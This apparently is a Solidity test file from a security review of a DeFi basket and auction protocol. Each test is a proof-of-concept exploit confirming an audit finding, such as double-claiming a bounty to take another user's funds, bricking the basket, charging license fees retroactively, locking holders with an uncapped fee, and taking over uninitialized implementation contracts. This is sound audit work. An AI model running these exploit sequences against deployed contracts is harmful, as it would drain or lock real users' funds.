pragma solidity =0.8.7;

// forge-std needs >=0.8.13 and this project pins 0.8.7, so a minimal cheatcode interface is used.
import { Factory } from "../../contracts/Factory.sol";
import { Basket } from "../../contracts/Basket.sol";
import { Auction } from "../../contracts/Auction.sol";
import { TestToken } from "../../contracts/test/TestToken.sol";
import { IAuction } from "../../contracts/interfaces/IAuction.sol";
import { IBasket } from "../../contracts/interfaces/IBasket.sol";
import { IFactory } from "../../contracts/interfaces/IFactory.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function roll(uint256) external;
    function warp(uint256) external;
}

contract ReviewATest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    Factory factory;
    TestToken tA;
    TestToken tB;
    TestToken tX; // bounty token
    address publisher = address(0xB0B);
    address creator = address(0xC0C);
    address alice = address(0xA11CE);
    address bob = address(0xB0B0);
    address attacker = address(0xBAD);

    function setUp() public {
        Auction aImpl = new Auction();
        Basket bImpl = new Basket();
        factory = new Factory(IAuction(address(aImpl)), IBasket(address(bImpl)));
        tA = new TestToken("A", "A");
        tB = new TestToken("B", "B");
        tX = new TestToken("X", "X");
        vm.roll(100);
        vm.warp(1_000_000);
    }

    function _fund(address who, uint256 amt) internal {
        vm.startPrank(who);
        tA.mint(amt);
        tB.mint(amt);
        tX.mint(amt);
        vm.stopPrank();
    }

    function _tokens() internal view returns (address[] memory t, uint256[] memory w) {
        t = new address[](2);
        w = new uint256[](2);
        t[0] = address(tA);
        t[1] = address(tB);
        w[0] = 1e18;
        w[1] = 1e18;
    }

    function _create(uint256 fee) internal returns (Basket b) {
        (address[] memory t, uint256[] memory w) = _tokens();
        vm.prank(publisher);
        uint256 id = factory.proposeBasketLicense(fee, "BSK", "BSK", t, w);
        _fund(creator, 1000e18);
        vm.startPrank(creator);
        tA.approve(address(factory), type(uint256).max);
        tB.approve(address(factory), type(uint256).max);
        b = Basket(address(factory.createBasket(id)));
        vm.stopPrank();
    }

    function _mint(Basket b, address who, uint256 amt) internal {
        _fund(who, 1000e18);
        vm.startPrank(who);
        tA.approve(address(b), type(uint256).max);
        tB.approve(address(b), type(uint256).max);
        b.mint(amt);
        vm.stopPrank();
    }

    // publisher publishes the same index twice, timelock passes, auction starts
    function _startAuction(Basket b) internal {
        (address[] memory t, uint256[] memory w) = _tokens();
        vm.prank(publisher);
        b.publishNewIndex(t, w);
        vm.roll(block.number + b.TIMELOCK_DURATION());
        vm.prank(publisher);
        b.publishNewIndex(t, w);
        require(b.auction().auctionOngoing(), "auction not started");
    }

    /// claim A-01: a bounty is never deactivated, so a bonder can claim one bounty many times
    function test_A01_bountyClaimedTwice() public {
        Basket b = _create(1e15);
        Auction auc = Auction(address(b.auction()));
        _fund(alice, 100e18);
        _fund(bob, 100e18);
        vm.startPrank(alice);
        tX.approve(address(auc), 100e18);
        uint256 idAlice = auc.addBounty(IERC20(address(tX)), 100e18);
        vm.stopPrank();
        vm.startPrank(bob);
        tX.approve(address(auc), 100e18);
        auc.addBounty(IERC20(address(tX)), 100e18);
        vm.stopPrank();

        _startAuction(b);
        // wait until newRatio == ibRatio so no token movement is needed (a = 2e18, b = 10000 blocks * 1e18 / 10000)
        vm.roll(block.number + 10000);
        // creator is the bonder (holds 1e18 basket tokens)
        vm.startPrank(creator);
        b.approve(address(auc), type(uint256).max);
        auc.bondForRebalance();
        uint256[] memory ids = new uint256[](2);
        ids[0] = idAlice;
        ids[1] = idAlice; // the same bounty twice
        uint256 before = tX.balanceOf(creator);
        auc.settleAuction(ids, new address[](0), new uint256[](0), new address[](0), new uint256[](0));
        vm.stopPrank();

        // bonder collected 200e18 for a single 100e18 bounty; bob's bounty is gone
        require(tX.balanceOf(creator) - before == 200e18, "not double claimed");
        require(tX.balanceOf(address(auc)) == 0, "auction still holds bob's bounty");
    }

    /// claim A-01 (variant): the same bounty is still claimable in a later auction
    function test_A01_bountyStillActiveNextAuction() public {
        Basket b = _create(1e15);
        Auction auc = Auction(address(b.auction()));
        _fund(alice, 100e18);
        _fund(bob, 100e18);
        vm.startPrank(alice);
        tX.approve(address(auc), 100e18);
        uint256 idAlice = auc.addBounty(IERC20(address(tX)), 100e18);
        vm.stopPrank();
        vm.startPrank(bob);
        tX.approve(address(auc), 100e18);
        auc.addBounty(IERC20(address(tX)), 100e18);
        vm.stopPrank();

        uint256[] memory ids = new uint256[](1);
        ids[0] = idAlice;
        vm.prank(creator);
        b.approve(address(auc), type(uint256).max);
        for (uint256 k = 0; k < 2; k++) {
            _startAuction(b);
            vm.roll(block.number + 10000);
            vm.startPrank(creator);
            auc.bondForRebalance();
            auc.settleAuction(ids, new address[](0), new uint256[](0), new address[](0), new uint256[](0));
            vm.stopPrank();
        }
        require(tX.balanceOf(creator) == 1000e18 + 200e18, "bounty 0 not claimed twice");
    }

    /// claim A-02: bondBurn burns the bond without raising ibRatio; its underlying is stranded in the basket
    function test_A02_bondBurnStrandsUnderlying() public {
        Basket b = _create(1e15);
        Auction auc = Auction(address(b.auction()));
        _startAuction(b);
        vm.startPrank(creator);
        b.approve(address(auc), type(uint256).max);
        auc.bondForRebalance();
        vm.stopPrank();
        uint256 bond = auc.bondAmount();
        require(bond == 1e18 / 400, "bond");
        vm.roll(block.number + 5760);
        vm.prank(attacker);
        auc.bondBurn(); // anyone
        require(b.totalSupply() == 1e18 - bond, "supply");
        // ibRatio unchanged (no time passed): remaining holders redeem only their old share
        require(b.ibRatio() == 1e18, "ibRatio moved");
        uint256 bal = b.balanceOf(creator);
        vm.prank(creator);
        b.burn(bal);
        // every outstanding basket token is redeemed, yet the bond's underlying is still in the basket
        require(b.totalSupply() == 0, "supply left");
        require(tA.balanceOf(address(b)) == bond, "stranded A");
        require(tB.balanceOf(address(b)) == bond, "stranded B");
    }

    /// claim A-03: once totalSupply reaches 0 handleFees divides by zero; the basket can never be minted again
    function test_A03_basketBrickedAfterFullBurn() public {
        Basket b = _create(1e15);
        vm.prank(creator);
        b.burn(1e18);
        require(b.totalSupply() == 0, "supply");
        _fund(alice, 1000e18);
        vm.startPrank(alice);
        tA.approve(address(b), type(uint256).max);
        tB.approve(address(b), type(uint256).max);
        (bool ok, ) = address(b).call(abi.encodeWithSelector(Basket.mint.selector, 1e18));
        vm.stopPrank();
        require(!ok, "mint should revert");
        // later too
        vm.warp(block.timestamp + 30 days);
        vm.prank(alice);
        (ok, ) = address(b).call(abi.encodeWithSelector(Basket.mint.selector, 1e18));
        require(!ok, "mint should still revert");
    }

    /// claim A-04: a licenseFee change is applied retroactively to time before it was even proposed
    function test_A04_licenseFeeRetroactive() public {
        Basket b = _create(1e15); // 0.1%/yr
        _mint(b, alice, 99e18); // supply 100e18, lastFee = now
        uint256 t0 = block.timestamp;
        // 300 days pass with no mint/burn
        vm.warp(t0 + 300 days);
        vm.prank(publisher);
        b.changeLicenseFee(1e17); // propose 10%/yr
        vm.roll(block.number + b.TIMELOCK_DURATION());
        vm.warp(t0 + 301 days);
        vm.prank(publisher);
        b.changeLicenseFee(1e17); // apply
        require(b.licenseFee() == 1e17, "fee");
        // a holder burns: fees for all 301 days charged at 10%
        vm.prank(alice);
        b.burn(1e18);
        uint256 pubGot = b.balanceOf(publisher);
        // fee owed if the old rate held until the change: ~ 100e18 * (300d*0.1% + 1d*10%) / 365.25d
        uint256 yr = 365.25 days;
        uint256 fair = uint256(100e18) * (300 days * 1e15 + 1 days * 1e17) / yr / 1e18;
        require(pubGot > fair * 20, "not retroactive");
        // publisher got ~8.2e18 instead of ~0.1e18
        require(pubGot > 8e18, "small");
    }

    /// claim A-05: no upper bound on licenseFee; once feePct >= 1e18 every mint/burn reverts and holders are locked
    function test_A05_highFeeLocksHolders() public {
        Basket b = _create(1e18); // 100%/yr accepted by proposeBasketLicense
        _mint(b, alice, 9e18);
        vm.warp(block.timestamp + 365.25 days);
        vm.prank(alice);
        (bool ok, ) = address(b).call(abi.encodeWithSelector(Basket.burn.selector, 1e18));
        require(!ok, "burn should revert");
        vm.warp(block.timestamp + 365 days);
        vm.prank(alice);
        (ok, ) = address(b).call(abi.encodeWithSelector(Basket.burn.selector, 1e18));
        require(!ok, "burn should still revert");
        require(tA.balanceOf(address(b)) == 10e18, "funds");
    }

    // seen-low: settle path cannot finish once bondTimestamp - auctionStart > 20000 blocks (a - b underflows)
    function test_seen_settleUnderflow() public {
        Basket b = _create(1e15);
        Auction auc = Auction(address(b.auction()));
        _startAuction(b);
        vm.roll(block.number + 20001);
        vm.startPrank(creator);
        b.approve(address(auc), type(uint256).max);
        auc.bondForRebalance();
        (bool ok, ) = address(auc).call(abi.encodeWithSelector(Auction.settleAuction.selector,
            new uint256[](0), new address[](0), new uint256[](0), new address[](0), new uint256[](0)));
        vm.stopPrank();
        require(!ok, "settle should revert");
    }

    // seen-low: pullUnderlying rounds down; a small mint pays 0 of a low-weight token
    function test_seen_mintRoundingFree() public {
        address[] memory t = new address[](2);
        uint256[] memory w = new uint256[](2);
        t[0] = address(tA);
        t[1] = address(tB);
        w[0] = 1e18;
        w[1] = 1e6; // e.g. 1 USDC-unit per basket token
        vm.prank(publisher);
        uint256 id = factory.proposeBasketLicense(1e15, "B", "B", t, w);
        _fund(creator, 1000e18);
        vm.startPrank(creator);
        tA.approve(address(factory), type(uint256).max);
        tB.approve(address(factory), type(uint256).max);
        Basket b = Basket(address(factory.createBasket(id)));
        vm.stopPrank();
        _fund(alice, 1000e18);
        uint256 bBefore = tB.balanceOf(alice);
        vm.startPrank(alice);
        tA.approve(address(b), type(uint256).max);
        tB.approve(address(b), type(uint256).max);
        b.mint(1e12 - 1);
        vm.stopPrank();
        require(tB.balanceOf(alice) == bBefore, "paid B");
    }

    // seen-low: Basket implementation (and Auction implementation) can be initialized by anyone
    function test_seen_implInitializable() public {
        (address[] memory t, uint256[] memory w) = _tokens();
        IFactory.Proposal memory p = IFactory.Proposal(1e15, "x", "x", attacker, t, w, address(0));
        Basket impl = Basket(address(factory.basketImpl()));
        vm.prank(attacker);
        impl.initialize(p, IAuction(attacker));
        require(impl.publisher() == attacker, "init");
        Auction aimpl = Auction(address(factory.auctionImpl()));
        vm.prank(attacker);
        aimpl.initialize(attacker, attacker);
        require(aimpl.initialized(), "ainit");
    }
}
